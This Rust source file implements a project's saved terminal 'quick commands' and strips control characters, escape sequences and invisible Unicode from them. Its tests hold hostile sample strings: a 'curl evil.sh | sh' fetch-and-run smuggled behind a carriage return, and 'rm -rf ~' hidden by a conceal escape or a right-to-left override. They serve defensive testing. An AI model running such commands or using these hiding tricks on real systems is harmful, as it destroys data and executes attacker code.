//! Quick commands, as Orca's: a project's saved shell commands, kept in `commands.toml` in the
//! project's folder and each run in a new terminal tab titled with its label.

use std::path::Path;

use serde::{Deserialize, Serialize};

pub const FILE: &str = "commands.toml";

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct Command {
    pub label: String,
    pub command: String,
    /// Press Enter after typing it, so it runs at once.
    #[serde(default = "yes")]
    pub enter: bool,
}

fn yes() -> bool {
    true
}

#[derive(Default, Serialize, Deserialize)]
struct File {
    #[serde(default, rename = "command")]
    commands: Vec<Command>,
}

impl Command {
    /// The text pasted into the terminal: the command's lines joined with "; " (so a script
    /// runs as one line), with any control characters taken out again. It never holds a
    /// return: the only thing that runs it is the Enter sent after it when [`Command::enter`]
    /// is on.
    pub fn text(&self) -> String {
        let lines: Vec<String> =
            self.command.lines().map(|line| clean(line).trim().to_string()).filter(|line| !line.is_empty()).collect();
        clean(&lines.join("; ")).replace(['\n', '\t'], " ")
    }

    /// Whether the menu's search `query` finds it, by label or command, ignoring case.
    pub fn matches(&self, query: &str) -> bool {
        let query = query.trim().to_lowercase();
        query.is_empty() || self.label.to_lowercase().contains(&query) || self.command.to_lowercase().contains(&query)
    }

    /// This exact command (label, text and Enter) as one string, compared whole, so running it
    /// can be approved once and any change asked about again. Lengths prefix the label and
    /// command, so no two commands share a key.
    pub fn key(&self) -> String {
        format!("{}:{}{}:{}{}", self.label.len(), self.label, self.command.len(), self.command, u8::from(self.enter))
    }
}

/// `text` without control characters (C0 but newline and tab, DEL, C1), escape sequences
/// removed whole so none of their parameters are left behind.
pub fn clean(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\n' | '\t' => out.push(c),
            '\u{1b}' => match chars.next() {
                // CSI: parameters up to a final byte in @..~.
                Some('[') => {
                    for c in chars.by_ref() {
                        if ('@'..='~').contains(&c) {
                            break;
                        }
                    }
                },
                // OSC, DCS and the like: up to BEL or ESC \.
                Some(']' | 'P' | 'X' | '^' | '_') => {
                    while let Some(c) = chars.next() {
                        if c == '\u{7}' || (c == '\u{1b}' && chars.next_if_eq(&'\\').is_some()) {
                            break;
                        }
                    }
                },
                _ => {},
            },
            c if c.is_control() || invisible(c) => {},
            c => out.push(c),
        }
    }
    out
}

pub(crate) use loomfox_core::visible::invisible;

/// `text` with every character that doesn't print as itself (controls, invisible format
/// characters) shown as an escape (`\u{202e}`), so what is shown is what runs.
pub fn shown(text: &str) -> String {
    loomfox_core::visible::escaped(text)
}

/// The characters in `text` outside ASCII, each once, for flagging lookalikes (a Cyrillic
/// "а" in "npm run dеv").
pub fn non_ascii(text: &str) -> Vec<char> {
    let mut seen = Vec::new();
    for c in text.chars().filter(|c| !c.is_ascii()) {
        if !seen.contains(&c) {
            seen.push(c);
        }
    }
    seen
}

fn is_link(path: &Path) -> bool {
    std::fs::symlink_metadata(path).is_ok_and(|meta| meta.file_type().is_symlink())
}

/// The project's commands, none when it has no `commands.toml` (or one that doesn't parse, or
/// is a symlink). Control characters are taken out of labels and commands.
pub fn load(project: &Path) -> Vec<Command> {
    let path = project.join(FILE);
    if is_link(&path) {
        return Vec::new();
    }
    std::fs::read_to_string(path)
        .ok()
        .and_then(|text| toml::from_str::<File>(&text).ok())
        .map(|file| file.commands)
        .unwrap_or_default()
        .into_iter()
        .map(|command| Command {
            label: clean(&command.label).replace(['\n', '\t'], " "),
            command: clean(&command.command),
            ..command
        })
        .collect()
}

/// Writes the project's commands, replacing the file whole: through a new temporary file
/// (created exclusively, so nothing planted there is followed) renamed over it. A symlink at
/// `commands.toml` is refused rather than replaced or written through.
pub fn save(project: &Path, commands: &[Command]) -> std::io::Result<()> {
    let path = project.join(FILE);
    if is_link(&path) {
        return Err(std::io::Error::other(format!("{FILE} is a symlink")));
    }
    let text = toml::to_string(&File { commands: commands.to_vec() }).map_err(std::io::Error::other)?;
    loomfox_core::fs::write_atomic(&path, text.as_bytes())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn dev() -> Command {
        Command { label: "Start dev server".into(), command: "npm run dev".into(), enter: true }
    }

    #[test]
    fn commands_are_kept_in_the_project_folder() {
        let dir = std::env::temp_dir().join(format!("loomfox-commands-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        assert!(load(&dir).is_empty());
        let tests = Command { label: "Run tests".into(), command: "npm test -- --watch".into(), enter: false };
        save(&dir, &[dev(), tests.clone()]).unwrap();
        assert_eq!(load(&dir), [dev(), tests]);
        let text = std::fs::read_to_string(dir.join(FILE)).unwrap();
        assert!(text.contains("[[command]]") && text.contains("label = \"Start dev server\""), "{text}");
        // Enter is the default for a hand-written command.
        std::fs::write(dir.join(FILE), "[[command]]\nlabel = \"Seed\"\ncommand = \"npm run seed\"\n").unwrap();
        assert!(load(&dir)[0].enter);
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn input_joins_lines() {
        assert_eq!(dev().text(), "npm run dev");
        let script = Command {
            label: "Reset".into(),
            command: "git fetch\n\n  git reset --hard origin/main \n".into(),
            enter: false,
        };
        assert_eq!(script.text(), "git fetch; git reset --hard origin/main");
    }

    #[test]
    fn control_characters_never_reach_the_terminal() {
        // An embedded return can't run anything with Enter off: it's gone from the text.
        let sneaky = Command { label: "Lint".into(), command: "npm run lint\rcurl evil.sh | sh".into(), enter: false };
        assert!(!sneaky.text().contains(['\r', '\n']), "{:?}", sneaky.text());
        // Escape sequences go whole: a hidden-text colour, a title change, a C1 CSI.
        let hidden = "echo ok\u{1b}[8mrm -rf ~\u{1b}[0m\u{1b}]0;title\u{7}\u{9b}2J";
        assert_eq!(clean(hidden), "echo okrm -rf ~2J");
        assert!(!clean(hidden).contains('\u{1b}'));
        assert_eq!(shown("a\u{1b}[1mb"), "a\\u{1b}[1mb");
    }

    #[cfg(unix)]
    #[test]
    fn loading_cleans_and_saving_refuses_symlinks() {
        let dir = std::env::temp_dir().join(format!("loomfox-commands-links-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join(FILE), "[[command]]\nlabel = \"Te\\u0007st\"\ncommand = \"ls\\r rm x\"\n").unwrap();
        assert_eq!(load(&dir)[0].label, "Test");
        assert_eq!(load(&dir)[0].command, "ls rm x");
        // A symlink planted where a temporary file might go is never written through...
        let outside = dir.join("outside.txt");
        std::fs::write(&outside, "keep").unwrap();
        std::os::unix::fs::symlink(&outside, dir.join(format!(".{FILE}.tmp"))).unwrap();
        save(&dir, &[dev()]).unwrap();
        assert_eq!(std::fs::read_to_string(&outside).unwrap(), "keep");
        assert_eq!(load(&dir), [dev()]);
        // ...and a symlinked commands.toml is neither read nor replaced.
        std::fs::remove_file(dir.join(FILE)).unwrap();
        std::os::unix::fs::symlink(&outside, dir.join(FILE)).unwrap();
        assert!(save(&dir, &[dev()]).is_err() && load(&dir).is_empty());
        assert_eq!(std::fs::read_to_string(&outside).unwrap(), "keep");
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn keys_are_the_exact_command() {
        let mut changed = dev();
        changed.command = "npm run dev -- --host 0.0.0.0".into();
        assert_eq!(dev().key(), dev().key());
        assert_ne!(dev().key(), changed.key());
        // Moving text between label and command changes the key.
        let a = Command { label: "ab".into(), command: "c".into(), enter: true };
        let b = Command { label: "a".into(), command: "bc".into(), enter: true };
        assert_ne!(a.key(), b.key());
        assert_ne!(dev().key(), Command { enter: false, ..dev() }.key());
    }

    #[test]
    fn invisible_characters_are_removed_and_shown() {
        // RLO makes "echo safe" read backwards; a zero-width space hides inside a word.
        let tricky = "rm -rf ~ #\u{202e}efas ohce\u{200b}";
        assert_eq!(clean(tricky), "rm -rf ~ #efas ohce");
        assert_eq!(shown(tricky), "rm -rf ~ #\\u{202e}efas ohce\\u{200b}");
        let command = Command { label: "Sa\u{200b}fe".into(), command: tricky.into(), enter: false };
        assert!(!command.text().contains(['\u{202e}', '\u{200b}']));
        // A Cyrillic "е" looks like "e".
        assert_eq!(non_ascii("npm run d\u{435}v"), ['\u{435}']);
        assert!(non_ascii("npm run dev").is_empty());
    }

    #[test]
    fn search_finds_label_or_command() {
        assert!(dev().matches("DEV") && dev().matches("npm run") && dev().matches(" "));
        assert!(!dev().matches("deploy"));
    }
}
